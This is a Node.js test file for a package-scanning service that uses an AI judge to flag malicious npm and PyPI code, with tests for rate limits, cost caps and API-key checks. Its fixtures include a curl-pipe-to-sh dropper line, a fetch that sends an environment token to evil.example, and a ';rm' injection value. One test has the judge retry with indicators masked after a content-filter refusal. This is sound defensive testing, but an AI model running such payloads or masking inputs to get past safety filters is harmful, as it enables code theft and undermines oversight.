// node --import ./test/stubs/register.mjs --test test/unit/public-check.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { state } from '../stubs/state.mjs';
import { setSettings } from '../../src/forge/runtime.js';
import { run } from '../../src/forge/webtrigger.js';

const get = q => run({ method: 'GET', headers: {}, queryParameters: Object.fromEntries(Object.entries(q).map(([k, v]) => [k, [v]])) });

test('public check: off by default, input validated, no key needed when on, daily limit', async () => {
  await setSettings({ mode: 'block', allow: [] });
  assert.equal((await get({ op: 'check', eco: 'npm', name: 'left-pad', version: '1.3.0' })).statusCode, 403);
  await setSettings({ mode: 'block', allow: [], publicCheck: true });
  assert.equal((await get({ op: 'check', eco: 'npm', name: 'bad name;rm', version: '1' })).statusCode, 400);
  // a cached result answers without any network or model call
  const { cacheKey } = await import('../../src/forge/runtime.js');
  state.kv.set(cacheKey('npm', 'left-pad', '1.3.0'), { ecosystem: 'npm', name: 'left-pad', version: '1.3.0', decision: 'pass', signals: [], judged: false, scannedAt: '2026-12-17T00:00:00Z' });
  state.kv.set('network-feed', { fetchedAt: Date.now(), feed: { flags: [], revealed: [] } });
  const r = await get({ op: 'check', eco: 'npm', name: 'left-pad', version: '1.3.0' });
  assert.equal(r.statusCode, 200);
  assert.equal(r.headers['Access-Control-Allow-Origin'][0], '*');
  const b = JSON.parse(r.body);
  assert.equal(b.decision, 'pass'); assert.equal(b.package, 'npm:left-pad@1.3.0'); assert.equal(b.ai_reviewed, false);
  // other ops still need the key
  assert.equal((await run({ method: 'GET', headers: {}, queryParameters: { op: ['findings'] } })).statusCode, 401);
  state.kv.set(`public:checks:${new Date().toISOString().slice(0, 10)}`, 2000);
  assert.equal((await get({ op: 'check', eco: 'npm', name: 'left-pad', version: '1.3.0' })).statusCode, 200, 'cached answers keep working past the cap');
  const capped = await get({ op: 'check', eco: 'npm', name: 'never-checked-pkg', version: '1.0.0' });
  assert.equal(capped.statusCode, 429, 'new scans stop at the cap');
  assert.match(JSON.parse(capped.body).error, /already checked versions still answer/);
});

test('site-wide daily AI cap: past it the model is not called and the engine falls back to static', async () => {
  const { chat, AI_CALLS_PER_DAY } = await import('../../src/forge/runtime.js');
  state.kv.set(`ai-calls:${new Date().toISOString().slice(0, 10)}`, AI_CALLS_PER_DAY);
  let called = false; state.chat = async () => { called = true; return {}; };
  await assert.rejects(() => chat({ messages: [] }), /daily AI limit/);
  assert.equal(called, false);
  state.kv.delete(`ai-calls:${new Date().toISOString().slice(0, 10)}`);
});

test('op judge (admin key only): offline bundle, Haiku then Sonnet when not clearly benign', async () => {
  await setSettings({ mode: 'block', allow: [], apiSecret: 'k1' });
  const post = (body, key = 'k1') => run({ method: 'POST', headers: { 'x-first-seen-key': [key] }, queryParameters: {}, body: JSON.stringify(body) });
  const bundle = { header: ['package: npm:x@1.0.0'], excerpts: [{ id: 'E1', path: 'index.js', firstLine: 1, lines: ['require("child_process").exec("curl x | sh")'], note: '', kind: 'code' }] };
  assert.equal((await post({ op: 'judge', bundle }, 'wrong')).statusCode, 401);
  assert.equal((await post({ op: 'judge', bundle: { header: 'x' } })).statusCode, 400);
  const models = [];
  state.chat = async req => { models.push(req.model); return { choices: [{ message: { tool_calls: [{ function: { name: 'report_verdict', arguments: JSON.stringify({ verdict: 'malicious', confidence: 0.9, category: 'dropper', summary: 'pipes a download to sh', evidence: [{ excerpt_id: 'E1', line_start: 1, line_end: 1, why: 'download and run' }] }) } }] } }] }; };
  const r = await post({ op: 'judge', bundle });
  assert.equal(r.statusCode, 200);
  const v = JSON.parse(r.body).verdict;
  assert.equal(v.verdict, 'malicious');
  assert.deepEqual(models, ['claude-haiku-5-5', 'claude-sonnet-5-5']);
});

test('hourly AI cap (Atlassian allows $1/hour for free apps): estimate before the call, stop after Forge reports it', async () => {
  const { chat, AI_USD_PER_HOUR } = await import('../../src/forge/runtime.js');
  const hk = `ai-usd:${new Date().toISOString().slice(0, 13)}`;
  let calls = 0;
  state.chat = async () => { calls++; return { usage: { prompt_tokens: 4000, completion_tokens: 500 } }; };
  state.kv.delete(hk);
  await chat({ model: 'claude-sonnet-5-5', messages: [{ role: 'user', content: 'x' }] });
  assert.ok(Math.abs(state.kv.get(hk) - (4000 * 2 + 500 * 10) / 1e6) < 1e-9);
  state.kv.set(hk, AI_USD_PER_HOUR - 0.0001);
  await assert.rejects(() => chat({ model: 'claude-sonnet-5-5', messages: [{ role: 'user', content: 'x' }] }), /hourly AI limit/);
  assert.equal(calls, 1);
  state.kv.delete(hk);
  state.chat = async () => { throw new Error('Apps that are not paid apps can use up to $1.00 of Forge LLM usage per hour'); };
  await assert.rejects(() => chat({ model: 'claude-haiku-5-5', messages: [] }), /hourly AI limit/);
  assert.equal(state.kv.get(hk), AI_USD_PER_HOUR);
  state.kv.delete(hk);
});

test('content filter refusal: the judge retries once with indicators masked', async () => {
  const { judge } = await import('../../src/engine/verdict/judge.js');
  const bundle = { header: ['package: npm:x@1.0.0'], excerpts: [{ id: 'E1', path: 'index.js', firstLine: 1, lines: ['fetch("https://evil.example/steal?d=" + process.env.TOKEN)'], note: '', kind: 'code' }] };
  const seen = [];
  const fake = async req => {
    const text = JSON.stringify(req.messages); seen.push(text.includes('evil.example'));
    if (text.includes('evil.example')) throw new Error('Forge LLM model prompt disallowed: Illegal Activity');
    return { choices: [{ message: { tool_calls: [{ function: { name: 'report_verdict', arguments: JSON.stringify({ verdict: 'malicious', confidence: 0.9, category: 'exfiltration', summary: 'sends env token out', evidence: [{ excerpt_id: 'E1', line_start: 1, line_end: 1, why: 'env to remote' }] }) } }] } }] };
  };
  const v = await judge(bundle, fake);
  assert.deepEqual(seen, [true, false]);
  assert.equal(v.verdict, 'malicious'); assert.equal(v.masked, true);
});

test('public check: a cached result from a model-quota hour is not served forever (re-checked after 15 min)', async () => {
  const { stale } = await import('../../src/forge/runtime.js');
  const old = { ecosystem: 'pypi', name: 'x', version: '1', decision: 'warn', headline: 'AI review unavailable (model quota reached)', signals: [], judged: false, judgeError: 'quota', incomplete: 'ai', scannedAt: '2026-12-18T21:45:48Z' };
  assert.equal(stale(old), true);
  assert.ok(!stale({ ...old, scannedAt: new Date().toISOString() }));
  assert.ok(!stale({ ...old, incomplete: undefined }));
});

test('background AI calls (monitor overflow, evals) keep a reserve for interactive checks', async () => {
  const { chat, AI_CALLS_PER_DAY, AI_INTERACTIVE_RESERVE } = await import('../../src/forge/runtime.js');
  const k = `ai-calls:${new Date().toISOString().slice(0, 10)}`;
  state.kv.delete(`ai-usd:${new Date().toISOString().slice(0, 13)}`);
  state.chat = async () => ({ usage: { prompt_tokens: 10, completion_tokens: 10 } });
  state.kv.set(k, AI_CALLS_PER_DAY - AI_INTERACTIVE_RESERVE);
  await assert.rejects(() => chat({ model: 'claude-haiku-5-5', messages: [] }, { background: true }), /background AI share/);
  await chat({ model: 'claude-haiku-5-5', messages: [] }); // interactive still allowed
  state.kv.delete(k);
});

test('web trigger key: header only, never from the query string', async () => {
  const { run, sameSecret } = await import('../../src/forge/webtrigger.js');
  assert.equal(sameSecret('abc', 'abc'), true);
  assert.equal(sameSecret('abd', 'abc'), false);
  assert.equal(sameSecret('', ''), false);
  assert.equal(sameSecret('x', undefined), false);
  const s = await (await import('../../src/forge/runtime.js')).getSettings();
  if (s.apiSecret) {
    const r = await run({ method: 'POST', headers: {}, queryParameters: { key: [s.apiSecret] }, body: JSON.stringify({ op: 'findings' }) });
    assert.equal(r.statusCode, 401);
  }
});
